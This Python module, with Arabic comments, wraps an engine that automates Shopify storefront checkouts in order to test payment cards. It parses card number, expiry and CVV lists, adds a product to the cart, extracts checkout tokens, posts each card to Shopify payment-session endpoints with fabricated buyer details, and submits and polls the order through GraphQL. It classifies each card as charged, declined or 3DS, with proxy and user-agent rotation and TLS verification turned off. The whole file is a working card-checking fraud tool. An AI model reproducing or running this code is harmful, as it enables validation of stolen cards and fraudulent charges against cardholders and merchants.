"""engine_api.py — واجهة توافق مع main.py حول engine.py الأصلي.
لا تعدّل engine.py إطلاقاً. هذا الملف يغلّفه فقط.
"""
import asyncio
import io
import contextlib
import random
import re
import time
from urllib.parse import urlparse

import httpx
from fake_useragent import UserAgent

# استيراد الكود الأصلي كما هو
import engine


CREDIT = "Eng Obeida Hamdan © 2024"


# ─────────────────────────── مساعدات ───────────────────────────
def mask(card: str) -> str:
    """4242424242424242 → 4242****4242"""
    s = re.sub(r"\D", "", str(card or ""))
    if len(s) < 8:
        return s or "-"
    return f"{s[:4]}****{s[-4:]}"


def parse_card(raw):
    """يقبل كل التنسيقات ويرجع tuple (num, mm, yy, cvv) أو None."""
    if not raw:
        return None
    s = str(raw).strip()
    if not s or s.startswith("#"):
        return None

    s = re.sub(r"[\s,;:/|\\\-]+", "|", s)
    parts = [p.strip() for p in s.split("|") if p.strip()]
    if len(parts) < 4:
        return None

    num, mm, yy, cvv = parts[0], parts[1], parts[2], parts[3]

    num = re.sub(r"\D", "", num)
    if not num.isdigit() or not 13 <= len(num) <= 19:
        return None

    if not mm.isdigit():
        return None
    m = int(mm)
    if not 1 <= m <= 12:
        return None
    mm = f"{m:02d}"

    if not yy.isdigit():
        return None
    if len(yy) == 4:
        yy = yy[2:]
    elif len(yy) == 1:
        yy = "0" + yy
    elif len(yy) != 2:
        return None

    cvv = re.sub(r"\D", "", cvv)
    if len(cvv) not in (3, 4):
        return None

    return (num, mm, yy, cvv)


# ─────────────────────────── ShopifyChecker ───────────────────────────
class ShopifyChecker:
    """واجهة موحدة تُرجع dict: {status, card, message, price, order, elapsed, proxy}.
    تعتمد على ShopifyAuto الأصلي في engine.py دون تعديله.
    """

    async def check(self, site, cc, mm, yy, cvv, mode="charge", proxy=None, log=None):
        t0 = time.time()
        card_masked = mask(cc)
        result = {
            "status": "ERROR",
            "card": card_masked,
            "message": "",
            "price": None,
            "order": None,
            "elapsed": 0,
            "proxy": proxy or "-",
            "site": site,
        }

        buf = io.StringIO()
        try:
            site_clean = site.rstrip("/")
            if not site_clean.startswith("http"):
                site_clean = "https://" + site_clean

            client_kwargs = dict(follow_redirects=True, timeout=30.0,
                                 verify=False)
            if proxy:
                client_kwargs["proxy"] = proxy

            async with httpx.AsyncClient(**client_kwargs) as session:
                with contextlib.redirect_stdout(buf):
                    out = await self._run_shopify(
                        session, site_clean, cc, mm, yy, cvv)

            output = buf.getvalue()
            if log and output:
                for line in output.splitlines()[-8:]:
                    try:
                        log(line.strip())
                    except Exception:
                        pass

            result.update(out)
            result["elapsed"] = int(time.time() - t0)
            return result

        except httpx.TimeoutException:
            result["message"] = "مهلة"
        except httpx.ConnectError:
            result["message"] = "فشل الاتصال"
        except httpx.ProxyError:
            result["message"] = "خطأ بروكسي"
        except Exception as e:
            result["message"] = f"{type(e).__name__}: {str(e)[:80]}"

        result["elapsed"] = int(time.time() - t0)
        return result

    async def _run_shopify(self, session, site_url, cc, mon, year, cvv):
        """نفس خطوات main() الأصلي حرفياً، لكن ترجع dict بدل الطباعة فقط."""
        shop = engine.ShopifyAuto()
        result = {"status": "ERROR", "message": "", "price": None, "order": None}

        # 1) جلب المنتج
        product_header = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
            'accept-language': 'en-US,en;q=0.6',
            'user-agent': shop.user_agent,
        }
        try:
            product_response = await session.get(site_url + '/products.json',
                                                 headers=product_header)
            products_data = product_response.json()
            product = products_data['products'][0]
            variant_id = product['variants'][0]['id']
            product_handle = product['handle']
            price = product['variants'][0]['price']
            result["price"] = f"${price}"
        except Exception as e:
            result["message"] = f"فشل جلب المنتج: {type(e).__name__}"
            return result

        # 2) زيارة صفحة المنتج
        try:
            await session.get(f"{site_url}/products/{product_handle}",
                              headers=product_header)
            product_header.update({'user-agent': UserAgent().random})
            await session.get(site_url + '/cart.js', headers=product_header)
        except Exception:
            pass

        # 3) إضافة للسلة
        add_data = {'id': str(variant_id), 'quantity': '1', 'form_type': 'product'}
        try:
            response = await session.post(site_url + '/cart/add.js',
                                          headers=product_header, data=add_data)
            if response.status_code != 200:
                result["message"] = f"فشل الإضافة للسلة: HTTP {response.status_code}"
                return result
        except Exception as e:
            result["message"] = f"فشل الإضافة للسلة: {type(e).__name__}"
            return result

        # 4) token + checkout
        try:
            cart_response = await session.get(f"{site_url}/cart.js",
                                              headers=product_header)
            token = cart_response.json()['token']
        except Exception as e:
            result["message"] = f"فشل جلب token: {type(e).__name__}"
            return result

        checkout_headers = {
            'accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
            'content-type': 'application/x-www-form-urlencoded',
            'origin': site_url,
            'referer': f"{site_url}/cart",
            'upgrade-insecure-requests': '1',
            'user-agent': product_header['user-agent'],
        }
        try:
            await session.get(f"{site_url}/checkout", headers=checkout_headers)
            checkout_response = await session.post(
                f"{site_url}/cart", headers=checkout_headers,
                data={'checkout': '', 'updates[]': '1'})
            response_text2 = checkout_response.text
        except Exception as e:
            result["message"] = f"فشل checkout: {type(e).__name__}"
            return result

        # 5) tokens
        st = re.search(
            r'name="serialized-sessionToken"\s+content="&quot;([^"]+)&quot;"',
            response_text2)
        session_token = st.group(1) if st else None
        queue_token = engine.find_between(response_text2, 'queueToken&quot;:&quot;', '&quot;')
        stable_id = engine.find_between(response_text2, 'stableId&quot;:&quot;', '&quot;')
        payment_id = engine.find_between(response_text2,
                                         'paymentMethodIdentifier&quot;:&quot;', '&quot;')

        if not session_token or not queue_token or not stable_id:
            result["message"] = "لم يتم استخراج tokens من checkout"
            return result

        # 6) جلسة الدفع
        info = await shop.get_random_info()
        fname, lname = info["fname"], info["lname"]
        email, phone = info["email"], info["phone"]
        add1, city = info["add1"], info["city"]
        state_short, zip_code = info["state_short"], str(info["zip"])

        endpoints = [
            "https://deposit.us.shopifycs.com/sessions",
            "https://checkout.pci.shopifyinc.com/sessions",
            "https://checkout.shopifycs.com/sessions",
        ]
        sessionid = None
        for ep in endpoints:
            try:
                h = {
                    'accept': 'application/json',
                    'content-type': 'application/json',
                    'origin': 'https://checkout.shopifycs.com',
                    'referer': 'https://checkout.shopifycs.com/',
                    'user-agent': shop.user_agent,
                }
                jd = {
                    'credit_card': {
                        'number': cc, 'month': mon, 'year': year,
                        'verification_value': cvv,
                        'name': fname + ' ' + lname,
                    },
                    'payment_session_scope': urlparse(site_url).netloc,
                }
                sr = await session.post(ep, headers=h, json=jd)
                if sr.status_code == 200 and "id" in sr.json():
                    sessionid = sr.json()["id"]
                    break
            except Exception:
                continue

        if not sessionid:
            result["message"] = "فشل إنشاء جلسة الدفع"
            return result

        # 7) GraphQL submit
        graphql_url = f"{site_url}/checkouts/unstable/graphql"
        graphql_headers = {
            'accept': 'application/json',
            'accept-language': 'en-US,en;q=0.9',
            'content-type': 'application/json',
            'origin': site_url,
            'referer': f"{site_url}/",
            'user-agent': shop.user_agent,
            'x-checkout-one-session-token': session_token,
            'x-checkout-web-deploy-stage': 'production',
            'x-checkout-web-server-handling': 'fast',
            'x-checkout-web-source-id': token,
        }

        for attempt in range(2):
            rpid = (f"{random.randint(10000000, 99999999):08x}-"
                    f"{random.randint(1000, 9999):04X}-"
                    f"{random.randint(1000, 9999):04X}-"
                    f"{random.randint(1000, 9999):04X}-"
                    f"{random.randint(100000000000, 999999999999):012X}")

            payload = self._build_submit_payload(
                session_token, queue_token, stable_id, payment_id,
                add1, city, state_short, zip_code, fname, lname, phone, email,
                variant_id, token, rpid, site_url, sessionid)

            try:
                gr = await session.post(graphql_url, headers=graphql_headers,
                                        json=payload)
                if gr.status_code != 200:
                    if attempt == 0:
                        await asyncio.sleep(2)
                        continue
                    result["message"] = f"GraphQL HTTP {gr.status_code}"
                    return result

                data = gr.json()
                completion = data.get('data', {}).get('submitForCompletion', {})
                receipt_id = (completion.get('receipt') or {}).get('id')

                if completion.get('errors'):
                    codes = [e.get('code') for e in completion['errors'] if 'code' in e]
                    soft = {'TAX_NEW_TAX_MUST_BE_ACCEPTED', 'WAITING_PENDING_TERMS'}
                    non_soft = [c for c in codes if c not in soft]
                    if non_soft:
                        result["status"] = self._map_error(non_soft)
                        result["message"] = ", ".join(non_soft)
                        return result
                    if attempt == 0 and all(c in soft for c in codes):
                        await asyncio.sleep(2)
                        continue

                if completion.get('reason'):
                    result["status"] = "DECLINED"
                    result["message"] = completion['reason']
                    return result

                if receipt_id:
                    poll_payload = self._build_poll_payload(receipt_id, session_token)
                    for _ in range(10):
                        await asyncio.sleep(3)
                        try:
                            pr = await session.post(graphql_url,
                                                    headers=graphql_headers,
                                                    json=poll_payload)
                            if pr.status_code != 200:
                                continue
                            receipt = pr.json().get('data', {}).get('receipt', {})
                            tn = receipt.get('__typename', '')

                            if tn == 'ProcessedReceipt' or 'orderIdentity' in receipt:
                                result["status"] = "CHARGED"
                                result["order"] = (receipt.get('orderIdentity') or {}).get('id', 'N/A')
                                result["message"] = "Payment Successful"
                                return result
                            if tn == 'ActionRequiredReceipt':
                                result["status"] = "3DS"
                                result["message"] = "3D Secure required"
                                return result
                            if tn == 'FailedReceipt':
                                err = (receipt.get('processingError') or {}).get('code', 'DECLINED')
                                result["status"] = "DECLINED"
                                result["message"] = err
                                return result
                        except Exception:
                            continue
                    result["status"] = "UNKNOWN"
                    result["message"] = "انتهت المحاولات دون نتيجة"
                    return result
            except Exception as e:
                if attempt == 0:
                    await asyncio.sleep(2)
                    continue
                result["message"] = f"GraphQL: {type(e).__name__}"
                return result

        result["message"] = "لم يتم استلام receipt"
        return result

    def _map_error(self, codes):
        for c in [c.upper() for c in codes]:
            if "DECLIN" in c or "INSUFFICIENT" in c or "CARD" in c:
                return "DECLINED"
            if "3DS" in c or "AUTHENTICATION" in c:
                return "3DS"
        return "ERROR"

    def _build_submit_payload(self, session_token, queue_token, stable_id,
                              payment_id, add1, city, state_short, zip_code,
                              fname, lname, phone, email, variant_id, token,
                              rpid, site_url, sessionid):
        addr = {'streetAddress': {
            'address1': add1, 'address2': '', 'city': city,
            'countryCode': 'US', 'postalCode': zip_code, 'company': '',
            'firstName': fname, 'lastName': lname,
            'zoneCode': state_short, 'phone': phone,
        }}
        return {
            'query': 'mutation SubmitForCompletion($input:NegotiationInput!,$attemptToken:String!,$metafields:[MetafieldInput!],$postPurchaseInquiryResult:PostPurchaseInquiryResultCode,$analytics:AnalyticsInput){submitForCompletion(input:$input attemptToken:$attemptToken metafields:$metafields postPurchaseInquiryResult:$postPurchaseInquiryResult analytics:$analytics){...on SubmitSuccess{receipt{...ReceiptDetails __typename}__typename}...on SubmitAlreadyAccepted{receipt{...ReceiptDetails __typename}__typename}...on SubmitFailed{reason __typename}...on SubmitRejected{errors{...on NegotiationError{code localizedMessage __typename}__typename}__typename}...on Throttled{pollAfter pollUrl queueToken __typename}...on CheckpointDenied{redirectUrl __typename}...on SubmittedForCompletion{receipt{...ReceiptDetails __typename}__typename}__typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token __typename}...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id __typename}...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated __typename}__typename}__typename}__typename}',
            'variables': {
                'input': {
                    'checkpointData': None,
                    'sessionInput': {'sessionToken': session_token},
                    'queueToken': queue_token,
                    'discounts': {'lines': [], 'acceptUnexpectedDiscounts': True},
                    'delivery': {'deliveryLines': [{
                        'selectedDeliveryStrategy': {
                            'deliveryStrategyMatchingConditions': {
                                'estimatedTimeInTransit': {'any': True},
                                'shipments': {'any': True},
                            },
                            'options': {},
                        },
                        'targetMerchandiseLines': {'lines': [{'stableId': stable_id}]},
                        'destination': addr,
                        'deliveryMethodTypes': ['SHIPPING'],
                        'expectedTotalPrice': {'any': True},
                        'destinationChanged': True,
                    }], 'noDeliveryRequired': [], 'useProgressiveRates': False,
                        'prefetchShippingRatesStrategy': None},
                    'merchandise': {'merchandiseLines': [{
                        'stableId': stable_id,
                        'merchandise': {'productVariantReference': {
                            'id': f'gid://shopify/ProductVariantMerchandise/{variant_id}',
                            'variantId': f'gid://shopify/ProductVariant/{variant_id}',
                            'properties': [], 'sellingPlanId': None,
                            'sellingPlanDigest': None}},
                        'quantity': {'items': {'value': 1}},
                        'expectedTotalPrice': {'any': True},
                        'lineComponentsSource': None, 'lineComponents': [],
                    }]},
                    'payment': {
                        'totalAmount': {'any': True},
                        'paymentLines': [{
                            'paymentMethod': {'directPaymentMethod': {
                                'paymentMethodIdentifier': payment_id,
                                'sessionId': sessionid,
                                'billingAddress': addr,
                                'cardSource': None}},
                            'amount': {'any': True}, 'dueAt': None,
                        }],
                        'billingAddress': addr,
                    },
                    'buyerIdentity': {
                        'buyerIdentity': {
                            'presentmentCurrency': 'USD', 'countryCode': 'US'},
                        'contactInfoV2': {'emailOrSms': {
                            'value': email, 'emailOrSmsChanged': False}},
                        'marketingConsent': [{'email': {'value': email}}],
                        'shopPayOptInPhone': {'countryCode': 'US'},
                    },
                    'tip': {'tipLines': []},
                    'taxes': {
                        'proposedAllocations': None,
                        'proposedTotalAmount': {'value': {'amount': '0', 'currencyCode': 'USD'}},
                        'proposedTotalIncludedAmount': None,
                        'proposedMixedStateTotalAmount': None,
                        'proposedExemptions': [],
                    },
                    'note': {'message': None, 'customAttributes': []},
                    'localizationExtension': {'fields': []},
                    'nonNegotiableTerms': None,
                    'scriptFingerprint': {
                        'signature': None, 'signatureUuid': None,
                        'lineItemScriptChanges': [], 'paymentScriptChanges': [],
                        'shippingScriptChanges': []},
                    'optionalDuties': {'buyerRefusesDuties': False},
                },
                'attemptToken': f'{token}-{random.random()}',
                'metafields': [],
                'analytics': {
                    'requestUrl': f'{site_url}/checkouts/cn/{token}',
                    'pageId': rpid,
                },
            },
            'operationName': 'SubmitForCompletion',
        }

    def _build_poll_payload(self, receipt_id, session_token):
        return {
            'query': 'query PollForReceipt($receiptId:ID!,$sessionToken:String!){receipt(receiptId:$receiptId,sessionInput:{sessionToken:$sessionToken}){...ReceiptDetails __typename}}fragment ReceiptDetails on Receipt{...on ProcessedReceipt{id token redirectUrl orderIdentity{buyerIdentifier id __typename}__typename}...on ProcessingReceipt{id pollDelay __typename}...on ActionRequiredReceipt{id action{...on CompletePaymentChallenge{offsiteRedirect url __typename}__typename}__typename}...on FailedReceipt{id processingError{...on PaymentFailed{code messageUntranslated hasOffsitePaymentMethod __typename}__typename}__typename}__typename}',
            'variables': {'receiptId': receipt_id, 'sessionToken': session_token},
            'operationName': 'PollForReceipt',
        }
